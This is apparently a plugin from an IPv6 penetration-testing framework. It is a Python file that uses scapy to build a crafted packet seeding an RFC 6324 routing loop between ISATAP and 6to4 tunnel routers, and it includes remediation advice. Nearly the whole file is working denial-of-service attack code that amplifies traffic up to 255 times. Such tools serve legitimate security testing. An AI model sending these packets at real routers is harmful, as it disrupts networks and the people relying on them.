"""Automatic-tunnel routing loop (survey 7.2, RFC 6324).

Root cause: two automatic tunnel routers (ISATAP, 6to4, 6rd - any combination except
6to4<->6to4) each assume the other holds a valid tunnel endpoint for an address derived
from its own prefix. A packet addressed to a fictitious address built from one router's
prefix and the other's IPv4, with a source built the mirror way, is encapsulated by one
router to the other, accepted (outer and embedded IPv4 match), forwarded back natively,
and repeats until the Hop Limit expires - "as many as 255 iterations" of amplification
(RFC 6324 Sec 3.3).

This seeds that loop. By DEFAULT the two crafted addresses form a vulnerable
ISATAP<->6to4 pairing (RFC 6324 Sec 3.2): the inner source is an ISATAP address in R1's
ISATAP prefix embedding R2's IPv4, and the inner destination a 6to4 address
(2002:V4::/48) in R2's prefix embedding R1's IPv4. These defaults are ILLUSTRATIVE of the
address structure - set --inner-src/--inner-dst (and --isatap-prefix/--r1-v4/--r2-v4) for
your two real target routers. Deliberately NOT a 6to4<->6to4 pair: RFC 6324 Sec 3.2 notes
that single combination does not loop, so the default crosses tunnel types.
"""
from __future__ import annotations

from ipaddress import IPv4Address, IPv6Address, IPv6Network

from scapy.layers.inet import IP
from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6
from scapy.layers.l2 import Ether

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


def _six2four(v4: str, host_v4: str | None = None) -> str:
    """Build a 6to4 address 2002:WWXX:YYZZ::/48 for an IPv4, optionally with a host IPv4."""
    base = (0x2002 << 112) | (int(IPv4Address(v4)) << 80)
    if host_v4 is not None:
        base |= int(IPv4Address(host_v4))
    return str(IPv6Address(base))


def _isatap(prefix64: str, v4: str) -> str:
    """Build the ISATAP address for an IPv4 in a /64 prefix: <prefix>::0:5efe:w.x.y.z."""
    net = IPv6Network(prefix64, strict=False)
    return str(IPv6Address(int(net.network_address) | (0x5EFE << 32) | int(IPv4Address(v4))))


class TunnelLoop(AttackPlugin):
    id = "tunnels-loop"
    name = "Automatic-tunnel routing loop (RFC 6324)"
    category = "tunnels"
    aliases = ("tunnel-loop", "rfc6324")
    description = (
        "Seed an RFC 6324 routing loop between two automatic tunnel routers: a crafted "
        "IPv6 packet bounces between them, amplifying until the Hop Limit expires."
    )
    survey_ref = "7.2"
    rfc_refs = ("RFC 6324 Sec 3.2", "RFC 6324 Sec 3.3")
    efficacy = (
        "Seeds a loop only between two automatic-tunnel routers that decapsulate without "
        "consistency checks (RFC 6324); relay ACLs or RFC 6324 mitigations prevent it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("r1-v4", "ISATAP router R1's IPv4 (injection point)", default="192.0.2.1"),
            PluginOption("r2-v4", "6to4 router R2's IPv4", default="192.0.2.2"),
            PluginOption("isatap-prefix", "R1's ISATAP /64 prefix (for the default inner source)",
                         default="2001:db8:a::/64"),
            PluginOption("outer-src", "outer IPv4 source", default="203.0.113.9"),
            PluginOption("outer-dst", "outer IPv4 destination to inject at (default R1's IPv4)",
                         default=None),
            PluginOption("hoplimit", "inner IPv6 Hop Limit (loop iteration budget, max 255)",
                         default=255, type=int),
            PluginOption("inner-src", "crafted inner IPv6 source (default: illustrative ISATAP "
                         "addr in R1's prefix embedding R2's IPv4 - override for your topology)",
                         default=None),
            PluginOption("inner-dst", "crafted inner IPv6 destination (default: illustrative "
                         "6to4 addr in R2's prefix embedding R1's IPv4 - override for your topology)",
                         default=None),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ARP resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        r1 = ctx.opt("r1-v4", "192.0.2.1")
        r2 = ctx.opt("r2-v4", "192.0.2.2")
        osrc = ctx.opt("outer-src", "203.0.113.9")
        odst = ctx.opt("outer-dst") or r1
        hlim = max(1, min(255, int(ctx.opt("hoplimit", 255))))
        # Default seed is a cross-type ISATAP<->6to4 pair (NOT the non-looping 6to4<->6to4):
        # inner source = ISATAP addr in R1's prefix embedding R2's IPv4; inner destination =
        # 6to4 addr in R2's prefix embedding R1's IPv4. Both overridable for a real topology.
        isrc = ctx.opt("inner-src") or _isatap(ctx.opt("isatap-prefix", "2001:db8:a::/64"), r2)
        idst = ctx.opt("inner-dst") or _six2four(r2, host_v4=r1)

        nmac = wire.peer_mac_v4(odst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        return [Ether(src=src_mac, dst=nmac) / IP(src=osrc, dst=odst)
                / IPv6(src=isrc, dst=idst, hlim=hlim) / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Apply RFC 6324 mitigations: verify the neighbor/endpoint before tunnelling, "
            "keep a known tunnel-router list, and drop packets whose embedded IPv4 is one of "
            "the router's own addresses; operational guidance in RFC 6343."
        )
